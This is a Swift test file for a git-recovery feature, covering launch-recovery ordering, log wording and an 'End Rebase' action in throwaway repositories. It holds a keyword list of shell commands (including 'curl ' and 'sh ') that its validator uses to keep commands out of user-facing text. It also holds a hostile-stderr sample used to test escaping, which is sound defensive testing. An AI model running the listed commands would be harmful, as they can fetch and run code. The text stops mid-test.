// H3 landing 1, round 6h (W6, `.orchestra-notes/h3-6h-plan.md`, section 4, 6h-W6; reviews X, Y and Z of round 6g):
// the recovery list and the interface.
//
// - X6g-3: the staging sweep is the LAST thing launch recovery does, after the list is published.
// - The launch log tells a record of a newer build from a record that failed the checks (both are offered Discard).
// - M49c: a record of a newer build that changed after it was listed says it was a newer build's.
// - H3-D170 (M52): a ship's rebase left stopped because of an autostash is ended by the app (End Rebase); the list
//   offers the app's action and never a command (H3-D159); the folder it runs in is the record's SOURCE checkout, and it
//   must still be a checkout of the repository the item was listed for.
// - Z6g-11 (2): the list shows a ship's retained or attention records as soon as the ship is over, without reconciling.
// - H3-D171 (as the supervisor decided it): "Open in Terminal" asks first for a chat inside an agent-writable root.
//
// Real git in throwaway repositories for the store's actions (plain git for the set-up, bounded: 30 s, then killed); the
// presentation, the scanner's arms and the walk over every string are pure. Every test carries `.hostGitTestTrust` (an
// isolated data root, a home that is not the developer's); the suites that need a repository inside an agent-writable
// root inject their trust snapshot with `HostGitTrust.$override`. Temporary folders: `nucleic-tests-6hw6-…` only. POSIX
// and DEBUG only (task-local seams). Each test's comment says why it fails on the code before this round and names the
// revert (the plan's section 6 table).
#if DEBUG && !os(Windows)
import Foundation
import Testing

#if canImport(Darwin)
import Darwin
#elseif canImport(Glibc)
import Glibc
#elseif canImport(Musl)
import Musl
#endif

@testable import NucleicCore

// MARK: - Helpers

private struct W6Failure: Error, CustomStringConvertible {
    let description: String
    init(_ description: String) { self.description = description }
}

/// Values a `@Sendable` seam records and the test reads (the seam must have been reached, or a pass proves nothing).
private final class W6Box: @unchecked Sendable {
    private let lock = NSLock()
    private var storedLines: [String] = []
    private var storedFlags: [Bool] = []

    func add(_ line: String) {
        lock.lock()
        storedLines.append(line)
        lock.unlock()
    }

    func flag(_ value: Bool) {
        lock.lock()
        storedFlags.append(value)
        lock.unlock()
    }

    var lines: [String] {
        lock.lock()
        defer { lock.unlock() }
        return storedLines
    }

    var flags: [Bool] {
        lock.lock()
        defer { lock.unlock() }
        return storedFlags
    }
}

private enum W6Git {
    static let identity = [
        "-c", "user.name=Nucleic Test", "-c", "user.email=test@nucleic.invalid", "-c", "commit.gpgsign=false",
    ]

    /// Plain git (never the app's runner), with a fixed identity, no system or global config, no editor. Bounded: killed
    /// after 30 seconds. Returns the status and the trimmed stdout; throws on a non-zero exit unless `allowFailure`.
    @discardableResult
    static func run(
        _ arguments: [String], in directory: String, allowFailure: Bool = false
    ) throws -> (status: Int32, out: String) {
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/usr/bin/env")
        process.arguments = ["git"] + identity + arguments
        process.currentDirectoryURL = URL(fileURLWithPath: directory)
        var environment = ProcessInfo.processInfo.environment
        for key in environment.keys where key.hasPrefix("GIT_") { environment.removeValue(forKey: key) }
        environment["GIT_CONFIG_NOSYSTEM"] = "1"
        environment["GIT_CONFIG_GLOBAL"] = "/dev/null"
        environment["GIT_TERMINAL_PROMPT"] = "0"
        environment["GIT_EDITOR"] = "true"
        process.environment = environment
        let output = FileManager.default.temporaryDirectory
            .appendingPathComponent("nucleic-tests-6hw6-out-\(UUID().uuidString)")
        FileManager.default.createFile(atPath: output.path, contents: nil)
        defer { try? FileManager.default.removeItem(at: output) }
        let handle = try FileHandle(forWritingTo: output)
        defer { try? handle.close() }
        process.standardOutput = handle
        process.standardError = FileHandle.nullDevice
        process.standardInput = FileHandle.nullDevice
        let exited = DispatchSemaphore(value: 0)
        process.terminationHandler = { _ in exited.signal() }
        try process.run()
        if exited.wait(timeout: .now() + 30) == .timedOut {
            process.terminate()
            _ = exited.wait(timeout: .now() + 5)
            throw W6Failure("git \(arguments.first ?? "") timed out")
        }
        let out = String(decoding: try Data(contentsOf: output), as: UTF8.self)
            .trimmingCharacters(in: .whitespacesAndNewlines)
        guard allowFailure || process.terminationStatus == 0 else {
            throw W6Failure("git \(arguments.joined(separator: " ")) exited \(process.terminationStatus)")
        }
        return (process.terminationStatus, out)
    }

    static func exists(_ path: String) -> Bool {
        var info = stat()
        return lstat(path, &info) == 0
    }

    static func canonical(_ path: String) -> String {
        guard let resolved = realpath(path, nil) else { return path }
        defer { free(resolved) }
        return String(cString: resolved)
    }
}

/// The records the tests plant: an integration the way the app writes one, with real paths.
private enum W6Records {
    static let object = String(repeating: "a", count: 40)

    static func integrate(
        common: String, target: String, source: String, sourceGitDir: String = "", branch: String = "feature",
        strategy: String = "merge", phase: GitOperationRecord.Phase, attention: String? = nil,
        retainedReason: String? = nil, acknowledged: Bool = false,
        schemaVersion: Int = GitOperationRecord.currentSchemaVersion
    ) -> GitOperationRecord {
        let op = GitOperationJournal.newOperationID()
        let now = Date(timeIntervalSince1970: 1_700_000_000)
        let targetPlace = GitOperationSafety.CheckoutIdentity(worktreePath: target, gitDir: "", commonDir: common)
        let sourcePlace = GitOperationSafety.CheckoutIdentity(
            worktreePath: source, gitDir: sourceGitDir, commonDir: common)
        return GitOperationRecord(
            schemaVersion: schemaVersion, operationID: op, kind: GitOperationRecord.integrateKind, createdAt: now,
            updatedAt: now, owner: .current, commonDir: common,
            target: .init(checkout: targetPlace, ref: "main", oidBefore: object, originalBranch: nil, originalHeadOID: nil),
            source: .init(checkout: sourcePlace, branch: branch, oid: object),
            strategy: strategy, commitMessage: "",
            stash: retainedReason.map {
                GitOperationRecord.StashState(
                    label: "nucleic-autoship \(op): set aside", baseOID: object, oid: object, recoveryRef: nil,
                    expectedTree: nil, applyHeadOID: nil, retainedReason: $0)
            },
            resultOID: nil, resync: nil, phase: phase, outcome: nil,
            attention: attention.map { GitOperationRecord.Attention(reason: $0, phase: phase) },
            acknowledgedAt: acknowledged ? now : nil, history: [])
    }

    static func reclaim(common: String, worktree: String, attention: String) -> GitOperationRecord {
        let op = GitOperationJournal.newOperationID()
        let place = GitOperationSafety.CheckoutIdentity(worktreePath: worktree, gitDir: "", commonDir: common)
        let now = Date(timeIntervalSince1970: 1_700_000_000)
        return GitOperationRecord(
            schemaVersion: GitOperationRecord.currentSchemaVersion, operationID: op,
            kind: GitOperationRecord.reclaimKind, createdAt: now, updatedAt: now, owner: .current, commonDir: common,
            target: .init(
                checkout: place, ref: "refs/heads/doomed", oidBefore: object, originalBranch: nil, originalHeadOID: nil),
            source: .init(checkout: place, branch: "doomed", oid: object),
            strategy: "reclaim", commitMessage: "", stash: nil, resultOID: nil, resync: nil,
            phase: .needsAttention, outcome: nil,
            attention: GitOperationRecord.Attention(reason: attention, phase: .needsAttention),
            acknowledgedAt: nil, history: [],
            reclaim: .init(
                flavor: .reclaim, step: .branchDeleted, repoRoot: worktree, worktreePath: worktree, branch: "doomed",
                deletesBranch: true, directoryPresent: false, branchTip: object,
                tipRef: GitOperationJournal.recoveryRef(op, "tip"), headOID: nil, headRef: nil,
                branchTipFinal: object, wipCommitted: false, removal: "removed", note: nil))
    }
}

/// A repository `q/r` (on `main`: `a.txt` "base", `b.txt` "b") inside the agent-writable root `q` of a scratch folder named
/// `nucleic-tests-6hw6-…`, and a folder of the user's at `outside`, outside every root. Every path is canonical.
@MainActor
private struct W6Fixture {
    let scratch: String
    let root: String
    let work: String
    let outside: String

    var common: String { work + "/.git" }
    var journal: GitOperationJournal { GitOperationJournal(commonDir: common) }
    var trust: HostGitTrustSnapshot {
        HostGitTrustSnapshot(recordedCommonDirectories: [common], agentWritableRoots: [root], exemptCommonDirectories: [])
    }

    init() throws {
        let raw = FileManager.default.temporaryDirectory
            .appendingPathComponent("nucleic-tests-6hw6-\(UUID().uuidString.replacingOccurrences(of: "-", with: "").prefix(12).lowercased())")
            .path
        try FileManager.default.createDirectory(atPath: raw, withIntermediateDirectories: true)
        scratch = W6Git.canonical(raw)
        root = scratch + "/q"
        work = root + "/r"
        outside = scratch + "/outside"
        do {
            try FileManager.default.createDirectory(atPath: work, withIntermediateDirectories: true)
            try FileManager.default.createDirectory(atPath: outside, withIntermediateDirectories: true)
            try W6Git.run(["init", "-q", "-b", "main", work], in: work)
            try W6Git.run(["config", "user.name", "Nucleic Test"], in: work)
            try W6Git.run(["config", "user.email", "test@nucleic.invalid"], in: work)
            try W6Git.run(["config", "commit.gpgsign", "false"], in: work)
            try Data("base\n".utf8).write(to: URL(fileURLWithPath: work + "/a.txt"))
            try Data("b\n".utf8).write(to: URL(fileURLWithPath: work + "/b.txt"))
            try W6Git.run(["add", "a.txt", "b.txt"], in: work)
            try W6Git.run(["commit", "-q", "-m", "initial"], in: work)
        } catch {
            try? FileManager.default.removeItem(atPath: scratch)
            throw error
        }
    }

    func remove() {
        try? FileManager.default.removeItem(atPath: scratch)
    }

    /// `body` with this fixture's repository inside an agent-writable root (not exempt) for the current task.
    func trusted<T>(_ body: () async throws -> T) async throws -> T {
        try await HostGitTrust.$override.withValue(trust) { try await body() }
    }

    func makeStore() throws -> AppStore {
        AppStore(
            database: try GRDBMetadataStore(path: nil), worktrees: GitWorktreeManager(),
            transcriptsDir: URL(fileURLWithPath: scratch + "/transcripts", isDirectory: true)
        ) { _ in ScriptedBackend { _, _ in } }
    }

    func plant(_ record: GitOperationRecord) throws {
        try FileManager.default.createDirectory(atPath: journal.directory, withIntermediateDirectories: true)
        try GitOperationJournal.encode(record).write(
            to: URL(fileURLWithPath: journal.directory + "/\(record.operationID).json"))
    }

    func plantRaw(_ name: String, _ text: String) throws {
        try FileManager.default.createDirectory(atPath: journal.directory, withIntermediateDirectories: true)
        try Data(text.utf8).write(to: URL(fileURLWithPath: journal.directory + "/" + name))
    }

    func path(inJournal name: String) -> String { journal.directory + "/" + name }

    /// A chat worktree `<work>/.nucleic/worktrees/chat` (branch `chat`) whose `rebase --autostash main` stopped on a
    /// conflict in `a.txt`, with the change to `b.txt` held as the rebase's autostash; and its admin directory.
    func stoppedRebase() throws -> (chat: String, admin: String) {
        let chat = work + "/.nucleic/worktrees/chat"
        try W6Git.run(["worktree", "add", "-q", "-b", "chat", chat], in: work)
        try Data("chat\n".utf8).write(to: URL(fileURLWithPath: chat + "/a.txt"))
        try W6Git.run(["commit", "-q", "-am", "chat edit"], in: chat)
        try Data("main\n".utf8).write(to: URL(fileURLWithPath: work + "/a.txt"))
        try W6Git.run(["commit", "-q", "-am", "main edit"], in: work)
        try Data("dirty\n".utf8).write(to: URL(fileURLWithPath: chat + "/b.txt"))
        let stopped = try W6Git.run(["rebase", "--autostash", "main"], in: chat, allowFailure: true)
        guard stopped.status != 0 else { throw W6Failure("the rebase did not stop") }
        let admin = common + "/worktrees/chat"
        guard W6Git.exists(admin + "/rebase-merge/autostash") else { throw W6Failure("the rebase holds no autostash") }
        return (chat, admin)
    }

    /// The deferred item of a stopped rebase in `chat`, as launch recovery lists it (the app's own reason).
    func rebaseItem(chat: String, admin: String) throws -> (item: GitRecoveryItem, record: GitOperationRecord) {
        let record = W6Records.integrate(
            common: common, target: work, source: chat, sourceGitDir: admin, branch: "chat", strategy: "rebase",
            phase: .integrating)
        let reason = HostGitAutostashKept(verb: "rebase").recoveryReason
        let item = try #require(GitRecoveryScanner.item(for: .deferred(record, reason), repository: journal.commonDir))
        return (item, record)
    }
}

private let w6ShellCommands = ["rm ", "mv ", "cp ", "ln ", "chmod", "chown", "sudo", "cd ", "touch ", "find ", "curl ", "sh "]

/// `text` without the free text a record holds: from `recordedLabel` and its opening curly quotation mark to the closing
/// one (the recorded text has its own curly quotes escaped, so the first closing one is the label's). What an agent wrote
/// is shown only there, as a quotation behind the label, never as the app's words (round 6d, F8).
private func w6WithoutRecordedText(_ text: String) -> String {
    var result = text
    let opening = HostGitRecoveryTexts.recordedLabel + " \u{201C}"
    while let start = result.range(of: opening) {
        guard let end = result.range(of: "\u{201D}", range: start.upperBound..<result.endIndex) else {
            result.removeSubrange(start.lowerBound..<result.endIndex)
            break
        }
        result.removeSubrange(start.lowerBound..<end.upperBound)
    }
    return result
}

/// What is wrong with `text` as a string the recovery list shows, by H3-D159 (outside the recorded quotation): a git or
/// git-lfs command that does not come right after the agent lead, a command for the agent without its reason, a shell
/// command, the old guard's options, a word about a terminal. Empty when nothing is.
private func w6Problems(in text: String) -> [String] {
    let outside = w6WithoutRecordedText(text)
    var problems: [String] = []
    for (before, span) in HostGitTextsRoundSixHTests.spans(in: outside) {
        if HostGitTextsRoundSixHTests.isGitCommand(span), !before.hasSuffix(HostGitRefusal.agentCommandLead) {
            problems.append("a git command for the user: `\(span)`")
        }
        for command in w6ShellCommands where span.hasPrefix(command) { problems.append("a shell command: `\(span)`") }
    }
    if outside.contains(HostGitRefusal.agentCommandLead), !outside.contains(" " + HostGitRefusal.agentSandboxReason) {
        problems.append("an agent command without its reason")
    }
    for banned in ["--no-pager", "core.hooksPath=", "core.fsmonitor=false"] where outside.contains(banned) {
        problems.append("the old guard: \(banned)")
    }
    if outside.lowercased().contains("terminal") { problems.append("a word about a terminal") }
    return problems
}

// MARK: - X6g-3, the launch log, M49c: launch recovery

@MainActor
@Suite("round 6h (W6): launch recovery", .serialized, .isolatedContainerSettings)
struct GitRecoveryLaunchRoundSixHTests {
    /// X6g-3's proof. The staging sweep starts only after the recovery list is published: the hook the sweep's detached
    /// task calls is told whether `gitRecovery.items` already held the item of the repository's unreadable record (a real
    /// project and repository, so the launch scan finds it). In round 6g the sweep ran before the index write-back and the
    /// scan, with an empty list, so the hook said false and the removal of a large leftover held the whole launch up.
    /// Revert (6c, row h-sweep-last): AppStore+GitRecovery.swift, `recoverInterruptedGitOperations`: move the
    /// `await Task.detached(priority: .utility) { … sweepStagingAtLaunch … }.value` block (and its hook lines) back to
    /// right before `await HostGitIndexWriteBack.recoverAtLaunch`: `flags == [false]`.
    @Test(.hostGitTestTrust) func theSweepRunsAfterTheRecoveryList() async throws {
        let f = try W6Fixture()
        defer { f.remove() }
        try f.plantRaw("junk.json", "{ not a record")
        let store = try f.makeStore()
        try await store.database.saveProject(Project(name: "W6", rootPath: f.work, defaultBranch: "main"))
        let seen = W6Box()
        let hook: @Sendable (Bool) -> Void = { seen.flag($0) }

        await AppStore.GitRecoveryTestHooks.$testSweepSawRecoveryItems.withValue(hook) {
            await store.recoverInterruptedGitOperations()
        }

        #expect(seen.flags == [true], "the sweep did not run exactly once after the list was published: \(seen.flags)")
        #expect(store.gitRecovery.items.count == 1, "the unreadable record was not listed")
    }

    /// The launch log names which kind of record is offered Discard: a record of a newer build, or a record that failed the
    /// checks. In round 6g every record offered Discard was logged as "a record that failed the checks", the newer build's
    /// too, which an owner reading the log would take for damage. Each line is the id (escaped, bounded; a file path), the
    /// kind, and the suffix; never the text a record holds.
    /// Revert (row h-m49c's neighbour): AppStore+GitRecovery.swift, the launch log in `recoverInterruptedGitOperations`:
    /// `(item.fromNewerBuild ? " (a record of a newer build)" : " (a record that failed the checks)")` → the second text
    /// alone: the first expectation fails (it names the newer build's record as one that failed the checks).
    @Test(.hostGitTestTrust) func theLaunchLogNamesNewerBuildRecords() async throws {
        let f = try W6Fixture()
        defer { f.remove() }
        let newer = W6Records.integrate(
            common: f.common, target: f.work, source: f.work, phase: .stashed,
            schemaVersion: GitOperationRecord.currentSchemaVersion + 1)
        try f.plant(newer)
        try f.plantRaw("junk.json", "{ not a record")
        let store = try f.makeStore()
        try await store.database.saveProject(Project(name: "W6", rootPath: f.work, defaultBranch: "main"))
        let box = W6Box()
        let capture: @Sendable (String) -> Void = { box.add($0) }

        await AppStore.GitRecoveryTestHooks.$testLogCapture.withValue(capture) {
            await store.recoverInterruptedGitOperations()
        }

        let newerLine = "Git recovery needs the user: "
            + GitRecoveryText.escaped(f.path(inJournal: "\(newer.operationID).json"), limit: 200)
            + " [journalUnreadable] (a record of a newer build)"
        let junkLine = "Git recovery needs the user: "
            + GitRecoveryText.escaped(f.path(inJournal: "junk.json"), limit: 200)
            + " [journalUnreadable] (a record that failed the checks)"
        #expect(box.lines.contains(newerLine), "lines: \(box.lines)")
        #expect(box.lines.contains(junkLine), "lines: \(box.lines)")
        // Neither line says the other's thing: the newer build's record is named once, and never as one that failed.
        let newerLines = box.lines.filter { $0.contains(newer.operationID) }
        #expect(newerLines.count == 1 && !(newerLines.first ?? "").contains("failed the checks"), "\(newerLines)")
    }

    /// M49c's proof. A record written by a newer version of Nucleic that vanished (or changed) between the listing and
    /// `offerDiscard` says so in its own words, decided on the structured flag; every other unreadable entry in the same
    /// state keeps M49b. Neither is offered an action.
    /// Before (round 6g, M49b for both): the newer build's record said "couldn't be read, and it changed after Nucleic
    /// listed it".
    /// Revert (row h-m49c): AppStore+GitRecovery.swift, `offerDiscard`: `item.fromNewerBuild ? …NewerBuild : …journalEntryChanged`
    /// → `HostGitRecoveryTexts.journalEntryChanged`: the first expectation fails.
    @Test(.hostGitTestTrust) func aVanishedNewerBuildRecordSaysSo() throws {
        let f = try W6Fixture()
        defer { f.remove() }
        try f.plantRaw("gop-6hw6-newer.json", "{}")
        try f.plantRaw("gop-6hw6-plain.json", "{ not a record")
        let newerPath = f.path(inJournal: "gop-6hw6-newer.json")
        let plainPath = f.path(inJournal: "gop-6hw6-plain.json")
        var newer = try #require(GitRecoveryScanner.item(
            for: .newerBuild(path: newerPath, version: 99), repository: f.journal.commonDir))
        var plain = try #require(GitRecoveryScanner.item(
            for: .unreadable(path: plainPath, reason: "not decodable"), repository: f.journal.commonDir))
        #expect(newer.fromNewerBuild && !plain.fromNewerBuild)

        try FileManager.default.removeItem(atPath: newerPath)
        try FileManager.default.removeItem(atPath: plainPath)
        GitRecoveryText.offerDiscard(&newer, journal: f.journal)
        GitRecoveryText.offerDiscard(&plain, journal: f.journal)

        #expect(newer.summary == HostGitRecoveryTexts.journalEntryChangedNewerBuild)
        #expect(newer.summary.contains("newer version of Nucleic"))
        #expect(newer.discardAction == nil && newer.discardListed == nil && newer.fromNewerBuild)
        #expect(newer.kind == .journalUnreadable)
        #expect(plain.summary == HostGitRecoveryTexts.journalEntryChanged)
        #expect(plain.discardAction == nil && plain.discardListed == nil)
        // The journal FOLDER's item keeps its own text (M49a) whatever the flag says.
        var folder = try #require(GitRecoveryScanner.item(
            for: .unreadable(path: f.journal.directory, reason: "not a folder"), repository: f.journal.commonDir))
        let kept = folder.summary
        GitRecoveryText.offerDiscard(&folder, journal: f.journal)
        #expect(folder.summary == kept)
    }
}

// MARK: - The scanner's `.deferred` arm, the rows, End Rebase's text

@Suite("round 6h (W6): End Rebase in the list")
struct GitRecoveryEndRebaseListRoundSixHTests {
    private let common = "/nucleic-tests-6hw6/p/.git"

    private func record(
        source: String = "/nucleic-tests-6hw6/p/.nucleic/worktrees/chat", acknowledged: Bool = false
    ) -> GitOperationRecord {
        W6Records.integrate(
            common: common, target: "/nucleic-tests-6hw6/p", source: source, branch: "chat", strategy: "rebase",
            phase: .integrating, acknowledged: acknowledged)
    }

    /// The scanner marks a deferred settlement `endsRebase` only for the app's own rebase-autostash reason, compared by
    /// bytes, and then names the folder the rebase RAN in: the record's SOURCE checkout (the chat's worktree), not the target
    /// checkout every other integration item names; the branch is the record's source branch. Anything else stays as it
    /// was: the merge autostash reason, a record's own words (even one that holds the reason), "lease already released".
    /// Before: no `endsRebase` field, the item named the target checkout.
    /// Revert (row h-endrebase, list half): AppStore+GitRecovery.swift, scanner `.deferred` arm: delete the
    /// `if HostPathBytes.same(why, …recoveryReason …) { item.endsRebase = true … }` block: the first expectation fails.
    @Test func onlyTheAppsOwnRebaseReasonMakesAnEndRebaseItem() throws {
        let rebaseReason = HostGitAutostashKept(verb: "rebase").recoveryReason
        let rebase = record()
        let item = try #require(GitRecoveryScanner.item(for: .deferred(rebase, rebaseReason), repository: common))
        #expect(item.endsRebase)
        #expect(item.kind == .needsDecision)
        #expect(item.checkoutPath == rebase.source.checkout.worktreePath)
        #expect(item.checkoutPath != rebase.target.checkout.worktreePath)
        #expect(item.sourceBranch == "chat")
        #expect(item.summary.contains(HostGitRecoveryTexts.endRebaseAction))

        // Not the rebase reason: the merge autostash reason, the lease text, a record's words, and near misses.
        let others = [
            HostGitAutostashKept(verb: "merge").recoveryReason, "lease already released", "x",
            "Run `git rebase --quit` now. " + rebaseReason, rebaseReason + " ", " " + rebaseReason,
            String(rebaseReason.dropLast()),
        ]
        for why in others {
            let plain = try #require(GitRecoveryScanner.item(for: .deferred(rebase, why), repository: common))
            #expect(!plain.endsRebase, "\(why)")
            #expect(plain.checkoutPath == rebase.target.checkout.worktreePath, "\(why)")
        }
        // A record with no folder for the rebase offers none; an acknowledged record is no item at all.
        let nowhere = try #require(GitRecoveryScanner.item(
            for: .deferred(record(source: ""), rebaseReason), repository: common))
        #expect(!nowhere.endsRebase)
        #expect(GitRecoveryScanner.item(for: .deferred(record(acknowledged: true), rebaseReason), repository: common) == nil)
    }

    /// The row of an End Rebase item offers End Rebase first and Acknowledge after it, and the accessor finds its title;
    /// the row's text is the item's summary as it is. No other item gets End Rebase: not a plain needs-decision item, not a
    /// kept stash, not an unreadable record, even when the flag is set on it by hand (the flag only counts on a
    /// needs-decision item). Fails before: no `endRebase` case, the row had only Acknowledge.
    /// Revert (row h-endrebase, row half): GitRecoveryPresentation.swift, `rows`: delete the `if item.kind == .needsDecision,
    /// item.endsRebase { … }` block.
    @Test func theRowOffersEndRebaseBeforeAcknowledge() throws {
        let reason = HostGitAutostashKept(verb: "rebase").recoveryReason
        let item = try #require(GitRecoveryScanner.item(for: .deferred(record(), reason), repository: common))
        let projects = [GitRecoveryProject(name: "App", rootPath: "/nucleic-tests-6hw6/p")]
        let row = try #require(GitRecoveryPresentation.rows(items: [item], projects: projects).first)
        #expect(row.actions == [
            .endRebase(title: HostGitRecoveryTexts.endRebaseAction),
            .acknowledge(title: GitRecoveryPresentation.acknowledgeTitle),
        ])
        #expect(row.endRebaseTitle == "End Rebase" && row.acknowledgeTitle == "Acknowledge")
        #expect(row.discardTitle == nil && row.restoreBranchTitle == nil && row.releaseBranchTitle == nil)
        #expect(row.text == item.summary)

        var plainItem = item
        plainItem.endsRebase = false
        let plain = try #require(GitRecoveryPresentation.rows(items: [plainItem], projects: projects).first)
        #expect(plain.actions == [.acknowledge(title: GitRecoveryPresentation.acknowledgeTitle)])
        #expect(plain.endRebaseTitle == nil)

        for kind in [GitRecoveryItem.Kind.stashRetained, .journalUnreadable, .branchRetained] {
            var odd = item
            odd.kind = kind
            let oddRow = try #require(GitRecoveryPresentation.rows(items: [odd], projects: projects).first)
            #expect(oddRow.endRebaseTitle == nil, "\(kind)")
        }
    }

    /// The `lastError` of an End Rebase that failed: the sentence, then git's own words (stderr only, never the command
    /// that failed: no text for a repository an agent can write names a git command), escaped and bounded; a refusal of the
    /// hardened runner in its own words; an empty stderr says that no reason was given. Hostile stderr (an escape sequence,
    /// a line break, far too much text) stays one escaped bounded line.
    /// Before: the plan's first form, `"\(error)"`, showed `commandFailed(command: "git rebase --quit", …)`.
    /// Revert: AppStore+GitRecovery.swift, `GitRecoveryText.endRebaseFailureText`: the `if let failure = error as? GitError`
    /// branch removed: the first expectation fails (the text holds "git rebase --quit").
    @Test func anEndRebaseFailureNeverShowsTheCommand() {
        let git = GitError.commandFailed(command: "git rebase --quit", status: 128, stderr: "fatal: No rebase in progress?\n")
        let text = GitRecoveryText.endRebaseFailureText(git)
        #expect(text == "Nucleic couldn't end the rebase: fatal: No rebase in progress?")
        #expect(!text.contains("git rebase") && !text.contains("commandFailed") && !text.contains("128"))

        #expect(GitRecoveryText.endRebaseFailureText(
            GitError.commandFailed(command: "git symbolic-ref HEAD refs/heads/chat", status: 1, stderr: " \n "))
            == "Nucleic couldn't end the rebase: no reason was given")

        let refusal = HostGitRefusal.settingsChangeNotSaved(repositoryHash: "0badc0de")
        #expect(GitRecoveryText.endRebaseFailureText(refusal).hasPrefix("Nucleic couldn't end the rebase: "))
        #expect(GitRecoveryText.endRebaseFailureText(refusal)
            .contains(GitRecoveryText.escaped(refusal.description, limit: 2000)))

        // Round 6k (RJ5-3, H3-D221; class T, tightening only): git's own words: 300 (the sentence's prefix "Nucleic couldn't
        // end the rebase: " is 33 code points); the app's refusals: 2000 (the refusal expectation above is unchanged).
        let hostile = "fatal: \u{1B}[31mbad\u{1B}[0m\n\u{202E}" + String(repeating: "x", count: 3000)
        let bounded = GitRecoveryText.endRebaseFailureText(
            GitError.commandFailed(command: "git rebase --quit", status: 128, stderr: hostile))
        #expect(!bounded.contains("\u{1B}") && !bounded.contains("\n") && !bounded.contains("\u{202E}"))
        #expect(bounded.hasSuffix("\u{2026}") && bounded.unicodeScalars.count < 360)
    }
}

// MARK: - End Rebase through the store

@MainActor
@Suite("round 6h (W6): End Rebase through the store", .serialized, .isolatedContainerSettings)
struct GitRecoveryEndRebaseStoreRoundSixHTests {
    /// Round 6i (H3-D180; class T): End Rebase acts only in a worktree the app's own database records as a chat's, so the
    /// tests that expect it to act record one first: the project (its root is the fixture's main checkout) and a chat
    /// whose worktree and branch are the ones given.
    private func recordChat(_ f: W6Fixture, in store: AppStore, worktree: String, branch: String) async throws {
        let moment = Date(timeIntervalSince1970: 1_700_000_000)
        let project = Project(name: "6hw6 project", rootPath: f.work, defaultBranch: "main", createdAt: moment)
        try await store.database.saveProject(project)
        try await store.database.saveSession(Session(
            id: SessionID(rawValue: "6hw6-chat-\(UUID().uuidString.prefix(8).lowercased())"), projectID: project.id,
            backend: .claudeCode, title: "6hw6 chat", worktreePath: worktree, branch: branch,
            transcriptPath: f.scratch + "/6hw6-chat.jsonl", createdAt: moment, updatedAt: moment))
    }

    /// H3-D170's proof, through the store's action (the git half has its own tests, W4's). In a chat worktree inside an
    /// agent-writable root, a `rebase --autostash` stopped on a conflict holding `b.txt`'s change as its autostash; the item
    /// is the one launch recovery lists. End Rebase: the rebase is over (no `rebase-merge`), HEAD names the chat's branch,
    /// the branch did not move, no file was checked out (`a.txt` keeps its conflict, `b.txt` its content, the index its
    /// unmerged entries), the autostash is in the stash list (one entry, holding the change), the record is acknowledged
    /// and stays as evidence in its phase, and the item leaves the list.
    /// Before (round 6g and the W0 stub): the item had no action; the rebase stayed in progress.
    /// Revert (row h-endrebase): AppStore+GitRecovery.swift, `endGitRecoveryRebase`: delete the `try await HostGitPlumbingCommit
    /// .endRebaseKeepingChanges(…)` call: the rebase is still in progress and the stash list is empty.
    @Test(.hostGitTestTrust) func endRebaseKeepsTheChangesAndTheFiles() async throws {
        let f = try W6Fixture()
        defer { f.remove() }
        let (chat, admin) = try f.stoppedRebase()
        let (item, record) = try f.rebaseItem(chat: chat, admin: admin)
        try f.plant(record)
        let chatTip = try W6Git.run(["rev-parse", "--verify", "refs/heads/chat^{commit}"], in: f.work).out
        let a = try Data(contentsOf: URL(fileURLWithPath: chat + "/a.txt"))
        let b = try Data(contentsOf: URL(fileURLWithPath: chat + "/b.txt"))
        let store = try f.makeStore()
        // Round 6i (class T): the chat the item's folder belongs to is recorded in the store's database.
        try await recordChat(f, in: store, worktree: chat, branch: "chat")
        store.gitRecovery.items = [item]
        store.lastError = nil

        let ended = try await f.trusted { await store.endGitRecoveryRebase(item.id) }

        #expect(ended)
        #expect(store.gitRecovery.items.isEmpty, "the item is still listed")
        #expect(store.lastError == nil)
        #expect(!W6Git.exists(admin + "/rebase-merge"), "the rebase is still in progress")
        #expect(try W6Git.run(["symbolic-ref", "HEAD"], in: chat).out == "refs/heads/chat")
        #expect(try W6Git.run(["rev-parse", "--verify", "refs/heads/chat^{commit}"], in: f.work).out == chatTip,
                "the chat's branch moved")
        #expect(try Data(contentsOf: URL(fileURLWithPath: chat + "/a.txt")) == a, "a file was checked out")
        #expect(try Data(contentsOf: URL(fileURLWithPath: chat + "/b.txt")) == b, "a file was checked out")
        let unmerged = try W6Git.run(["ls-files", "-u"], in: chat).out
        #expect(!unmerged.isEmpty, "the unmerged entries are gone")
        let stashes = try W6Git.run(["stash", "list"], in: chat).out
        #expect(stashes.split(separator: "\n").count == 1, "stash list: \(stashes)")
        #expect(try W6Git.run(["show", "stash@{0}:b.txt"], in: chat).out == "dirty")
        // The record stays as evidence, acknowledged, in the phase it had.
        let kept = try await f.trusted { try f.journal.entries() }
        let found = kept.compactMap { entry -> GitOperationRecord? in
            if case .record(let r) = entry, r.operationID == record.operationID { return r }
            return nil
        }
        #expect(found.count == 1 && found.first?.acknowledgedAt != nil && found.first?.phase == .integrating)
    }

    /// A failure leaves the item listed and says why: with no rebase in progress git refuses `rebase --quit`; the item
    /// stays, the action answers false, and `lastError` is the sentence with git's words and without the command. The
    /// repository is as it was.
    /// Revert: AppStore+GitRecovery.swift, `endGitRecoveryRebase`: the `catch` sets no `lastError` (or `return false`
    /// becomes `return true`): the expectations on `lastError` / the answer fail.
    @Test(.hostGitTestTrust) func aFailedEndRebaseKeepsTheItemAndSaysWhy() async throws {
        let f = try W6Fixture()
        defer { f.remove() }
        // Round 6i (class T): the item is the one of a real stopped rebase in a recorded chat's worktree (End Rebase now
        // acts only there, and only while `rebase-merge/head-name` names the item's branch), so the failure has to come
        // from git itself: a hook, right before the `rebase --quit` call spawns, takes the rebase state away (as a rebase
        // that was ended meanwhile would be), and git refuses `--quit` with no rebase in progress.
        let (chat, admin) = try f.stoppedRebase()
        let (item, record) = try f.rebaseItem(chat: chat, admin: admin)
        try f.plant(record)
        let store = try f.makeStore()
        try await recordChat(f, in: store, worktree: chat, branch: "chat")
        store.gitRecovery.items = [item]
        let head = try W6Git.run(["rev-parse", "HEAD"], in: chat).out
        let takeTheRebaseAway: @Sendable (String) -> Void = { verb in
            if verb == "rebase" { try? FileManager.default.removeItem(atPath: admin + "/rebase-merge") }
        }

        let ended = try await f.trusted {
            await NucleicCore.GitRunner.HostGitTestHooks.$beforeSpawnCheck.withValue(takeTheRebaseAway) {
                await store.endGitRecoveryRebase(item.id)
            }
        }

        #expect(!ended)
        #expect(store.gitRecovery.items.map(\.id) == [item.id])
